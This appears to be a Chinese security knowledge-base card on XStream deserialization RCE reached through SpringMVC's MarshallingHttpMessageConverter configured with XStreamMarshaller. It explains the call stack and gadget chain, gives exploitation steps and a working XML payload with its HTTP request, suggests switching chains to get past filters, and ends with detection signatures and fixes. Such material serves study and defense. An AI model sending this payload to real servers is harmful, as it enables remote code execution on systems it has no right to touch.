---
id: web-java-deserialization-xstream-springmvc-marshalling-xstreammarshaller-xml-entry
title: SpringMVC 配 MarshallingHttpMessageConverter + XStreamMarshaller：@RequestBody 接口收到 Content-Type application/xml 请求体即经 HttpMessageConverter→XStreamMarshaller.doUnmarshal→XStream.unmarshal 触发反序列化 RCE
type: scenario
domain: web
path: web/java/deserialization/xstream
technique: springmvc-marshallinghttpmessageconverter-xstreammarshaller-xml-entry
tags:
- java
- spring
- springmvc
- xstream
- deserialization
- http-message-converter
- xml
- rce
- trigger
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1442
  verified_at: '2026-12-20T22:37:20+08:00'
  notes: 已对照原文与截图（图 02 配置代码、图 03 Burp 请求/400 响应与计算器弹窗）核对：@Bean XStreamMarshaller + MarshallingHttpMessageConverter 配置、Content-Type application/xml、调用栈到 XStreamMarshaller.doUnmarshal、sorted-set/dynamic-proxy/EventHandler→ProcessBuilder.start 链、Content-Length 372 与 response message 引文、XStream 1.4.7 起需手动安全设置、afterPropertiesSet 重建 xstream 的修复坑位均与原文一致；原文未给 Spring/XStream 受影响区间，未设 affected_versions；cve=[]。
url: /docs/web/java/deserialization/xstream/web-java-deserialization-xstream-springmvc-marshalling-xstreammarshaller-xml-entry/
draft: false
kb_aliases:
- SpringMVC XStreamMarshaller 反序列化
- MarshallingHttpMessageConverter XStream
- Spring MVC XML 请求体反序列化
- application/xml XStream RCE
- Spring OXM XStream 入口
- XStreamMarshaller doUnmarshal
- S2-052 扫描误报 SpringMVC
---

## 一句话结论

SpringMVC/Spring Boot 应用若把 `MarshallingHttpMessageConverter` 的 marshaller/unmarshaller 配成 `XStreamMarshaller`（为了让接口支持 XML 版 REST 的常见做法）且未初始化 XStream 安全框架，则任何由该 converter 读取请求体的接口（典型是 `@RequestBody` 参数）在收到 `Content-Type: application/xml`（或 `text/xml`、`application/*+xml`）时，会依次经 `RequestResponseBodyMethodProcessor` → `MarshallingHttpMessageConverter.readFromSource` → `AbstractMarshaller.unmarshal` → `XStreamMarshaller.doUnmarshal` → `XStream.unmarshal` 把 body 当 XStream XML 反序列化；提交 `sorted-set` + `dynamic-proxy`（`java.beans.EventHandler` → `ProcessBuilder.start`）等 XStream payload 即可 RCE。响应常是 400/500 异常，但命令已执行。

## 原理

- **HttpMessageConverter 机制**：Spring MVC 用 `HttpMessageConverter` 在 HTTP body 与 Java 对象之间转换（接口方法：`canRead`/`canWrite`/`getSupportedMediaTypes`/`read`/`write`）。其中 `MarshallingHttpMessageConverter` 基于 Spring OXM 的 `Marshaller`/`Unmarshaller` 做 XML 序列化/反序列化：`Unmarshaller` 负责把请求 body 的 XML 还原成 Java 对象（Controller 方向），`Marshaller` 负责响应时把对象写成 XML（图 01）。把二者都设为 `XStreamMarshaller` 后，XML ↔ 对象的转换实际由 XStream 完成。
- **Spring Boot 典型配置（图 02）**：

  ```java
  @Bean
  public XStreamMarshaller xStreamMarshaller() {
      XStreamMarshaller marshaller = new XStreamMarshaller();
      return marshaller;
  }
  @Bean
  public MarshallingHttpMessageConverter marshallingHttpMessageConverter() {
      MarshallingHttpMessageConverter converter = new MarshallingHttpMessageConverter();
      converter.setMarshaller(xStreamMarshaller());
      converter.setUnmarshaller(xStreamMarshaller());
      return converter;
  }
  ```

  `MarshallingHttpMessageConverter` 默认处理的 MIME 为 `application/xml`、`text/xml`、`application/*+xml`（可用注入的 converter 调 `getSupportedMediaTypes` 查看）。外部只要把 Content-Type 改成这些类型，就会把 body 交给该 converter。
- **请求处理调用栈（图 04 调试确认）**：`InvokableHandlerMethod.getMethodArgumentValues` → `RequestResponseBodyMethodProcessor.resolveArgument` → `AbstractMessageConverterMethodArgumentResolver.readWithMessageConverters` (207) → `AbstractHttpMessageConverter.read` (198) → `AbstractXmlHttpMessageConverter.readInternal` (64) → `MarshallingHttpMessageConverter.readFromSource` (131) → `AbstractMarshaller.unmarshal` (361) → `XStreamMarshaller.unmarshalStreamSource` (748) → `unmarshalInputStream` (799、807) → `unmarshalReader` (817) → `XStreamMarshaller.doUnmarshal` (826)。
- **XStream 这一跳（图 05）**：`XStreamMarshaller` 最终调用 XStream 的 `MarshallingStrategy.unmarshal(root, reader, dataHolder, converterLookup)`，即 XStream 自身的反序列化；同一截图里能看到未初始化安全框架时的告警 `System.err.println("Security framework of XStream not initialized, XStream is probably ...")`。原文说明：XStream 1.4.7 起对反序列化漏洞有缓解措施（`addPermission`/`allowTypes`/`denyTypes` 等白黑名单），但必须由开发者手动设置；不设置就仍是任意类型可实例化的 XStream 反序列化。
- **payload 触发链（sorted-set）**：`<sorted-set>` 由 `TreeSetConverter` 解析，内部 `TreeMapConverter.populateTreeMap` 逐对 entry 递归解析后 `result.putAll(sortedMap)` → `TreeMap.put` 在 root 为 null 时先 `compare(key, key)`，comparator 为 null 时调用 `((Comparable) k1).compareTo(k2)`。key 为 `<dynamic-proxy>`：`DynamicProxyConverter.unmarshal` 按 `<interface>java.lang.Comparable</interface>` 生成代理（调试里是 $Proxy65），handler 为 `<handler class="java.beans.EventHandler">`，`target` 为 `java.lang.ProcessBuilder`、`action` 为 `start`、`command` 为要执行的命令（图 06：arg0=$Proxy65、h=EventHandler(action="start", target=ProcessBuilder)；图 07：ProcessBuilder.command=[0]="calc"）。
- **EventHandler 的反射调用**：代理的 `compareTo` 进入 `EventHandler.invoke` → `invokeInternal`：在 `listenerMethodName` 为空时把 `action` 当作目标方法名，`Statement.getMethod(target.getClass(), action, argTypes)` 解析出 `ProcessBuilder.start()`，再 `MethodUtil.invoke(targetMethod, target, newArgs)` 执行——最终等价 `new ProcessBuilder(command).start()`。
- **为什么成立**：`java.beans.EventHandler`、`java.lang.ProcessBuilder` 都是标准 JDK 类，不依赖第三方 gadget 库；`TreeMap.put` 的键比较在反序列化过程中自动触发，不需要业务代码再调用任何方法；Spring 只是把 `XStream.fromXML` 换了个 HTTP 入口。
- **同源性（S2-052 扫描告警）**：原文 TL;DR——内网扫描平台的 S2-052（Struts2 REST + XStream）扫描插件在某业务线扫出 RCE，但该业务并没有用 Struts2；深入分析发现是 SpringMVC 的 `MarshallingHttpMessageConverter` 使用 `XStreamMarshaller` 不当所致。二者触发原理都是"Content-Type: application/xml 的 body 被交给 XStream"。排查 S2-052 告警时应注意 SpringMVC 侧同款入口。

## 触发条件

- SpringMVC/Spring Boot 应用注册了 `MarshallingHttpMessageConverter`，marshaller/unmarshaller 设为 `XStreamMarshaller`，且该 converter 在请求处理链中生效（能处理 `application/xml`/`text/xml`/`application/*+xml`）；
- 存在由 `HttpMessageConverter` 读取 body 的接口（典型是 `@RequestBody` 参数，任何可被该 converter 读的 POJO 类型都行）；
- XStream 未初始化安全框架（未 `addPermission`/`allowTypes`/`denyTypes`），且 XStream 版本允许所用 gadget 类型（原文用的 EventHandler/ProcessBuilder 链适用于旧版或未启用安全框架的情况）；
- 请求 `Content-Type: application/xml`（`text/xml`、`application/*+xml` 亦可）；
- 标准 JDK 提供 `java.beans.EventHandler`、`java.lang.ProcessBuilder`，进程有权限执行目标命令。

## 利用步骤

1. 确认目标为 Spring/SpringMVC，并找到接受请求体的接口（`@RequestBody`）。对接口以 `Content-Type: application/xml` 发 XML body；S2-052 类扫描器在非 Struts2 目标上报出时，优先怀疑 SpringMVC + XStreamMarshaller。
2. 准备 XStream payload：原文用 marshalsec 构造并发送；也可手写 `sorted-set + dynamic-proxy EventHandler ProcessBuilder` XML（见 PoC）。
3. 以 `Content-Type: application/xml` POST 到接口（原文示例 `POST /test`，Content-Length 372）。
4. 观察响应：常返回 400/500，message 里带 `org.springframework.oxm.UnmarshallingFailureException: XStream unmarshalling exception; nested exception is com.thoughtworks.xstream.converters.ConversionException`（例：`java.lang.ProcessImpl cannot be cast to java.lang.Integer`，`class: java.util.TreeSet`，`converter-type: ...TreeSetConverter`，以及目标 controller 的参数类 `Could not read [class …User]`）——异常发生在命令执行之后，原文用 `calc` 验证计算器已弹出（图 03）。
5. 若被 XStream 安全框架拦下（异常提示类型不允许），换 marshalsec 里未被禁的其他 XStream 链（如 ImageIO 等，见 xstream 目录其他卡）。

## PoC

```xml
<sorted-set>
  <dynamic-proxy>
    <interface>java.lang.Comparable</interface>
    <handler class="java.beans.EventHandler">
      <target class="java.lang.ProcessBuilder">
        <command>
          <string>calc</string>
        </command>
      </target>
      <action>start</action>
    </handler>
  </dynamic-proxy>
</sorted-set>
```

```http
POST /test HTTP/1.1
Host: 127.0.0.1
Content-Type: application/xml
Content-Length: 372

<sorted-set>…（上面的 XML）…</sorted-set>
```

原文图 03 的 Burp 请求在 `sorted-set` 内还放了一个 `<string>foo</string>` 元素；响应 400 的 JSON 中 `message` 为 `Could not read [class com.example.demo.User]; nested exception is org.springframework.oxm.UnmarshallingFailureException: XStream unmarshalling exception; nested exception is com.thoughtworks.xstream.converters.ConversionException:…`（cause-exception: java.lang.ClassCastException；cause-message: java.lang.ProcessImpl cannot be cast to java.lang.Integer），同时计算器窗口已弹出。

## 变体与关联

- 关联：[[web-java-deserialization-xstream-sortedset-dynamicproxy-eventhandler-processbuilder]]——同一条 sorted-set/dynamic-proxy/EventHandler→ProcessBuilder gadget 链（从 `XStream.fromXML` 直接入口视角）；本卡讲 SpringMVC 的 HTTP 入口与配置面。
- 关联：[[web-java-framework-struts2-s2-052-rest-xstream-xml-rce]]——Struts2 REST 插件按 Content-Type=application/xml 走 XStream（CVE-2017-9805）；S2-052 扫描器会同时命中本场景，排查时要区分是 Struts2 还是在 SpringMVC 上用 XStreamMarshaller。
- 关联：[[web-java-framework-spring-actuator-eureka-client-xstream-deserialization-rce]]——Spring 体系内另一条 XStream 反序列化入口（Eureka 客户端的注册中心响应）。
- 变体：XStream 链可换（marshalsec.XStream 可生成 ImageIO/EventHandler 等多种 payload；CVE-2020-26217 / 2021 系列链见 xstream 目录其他卡）；根节点也可换成 `<map>`（MapConverter）等其他集合容器。
- 变体：只要目标注册了这种 converter，任何 `@RequestBody` 接口都成为入口，不限于示例的 `/test`。
- 边界：原文未标注 Spring/XStream 的精确版本（截图里 XStream 已带 `Security framework of XStream not initialized` 告警，说明版本 ≥ 1.4.7 但未设置权限）；本卡不写 affected_versions。

## 检测与防御

- 配置：必须用 XStreamMarshaller 时，启用 XStream 安全框架（`XStream.setupDefaultSecurity` / `addPermission` / `allowTypes` / `allowTypesByRegExp` / `allowTypesByWildcard` / `denyTypes` / `denyTypesByWildcard` 等，图 08）建立白名单或黑名单；
- **修复坑位（图 09）**：`XStreamMarshaller` 实现 `InitializingBean`，`afterPropertiesSet()` 里执行 `this.xstream = buildXStream()` 重建 XStream。若在注入 `XStreamMarshaller` bean 时（初始化前）对它的 xstream 设安全策略，会被这次重建重置而失效；原文建议在设置 `MarshallingHttpMessageConverter` 时取出其中的 `XStreamMarshaller`，再对它的 xstream 对象做安全设置（即 afterPropertiesSet 之后）。
- 彻底做法：放弃 XStreamMarshaller 改用 spring-oxm 其他 marshaller，或直接换掉 MarshallingHttpMessageConverter（如 Jackson XML/JAXB）；黑白名单维护成本高，XStream 官方黑名单也有被绕过的风险。
- 检测：日志/响应出现 `org.springframework.oxm.UnmarshallingFailureException: XStream unmarshalling exception`、`com.thoughtworks.xstream.converters.ConversionException`、`TreeSetConverter` 等；启动/运行日志出现 `Security framework of XStream not initialized, XStream is probably vulnerable`；HTTP 请求 `Content-Type: application/xml` 且 body 含 `<dynamic-proxy>`、`<sorted-set>`、`class="java.beans.EventHandler"`、`java.lang.ProcessBuilder` 等特征。
- WAF：拦截 XML body 中 `dynamic-proxy`/`EventHandler`/`ProcessBuilder` 等已知 gadget 特征（可被换链绕过，仅作缓解）。
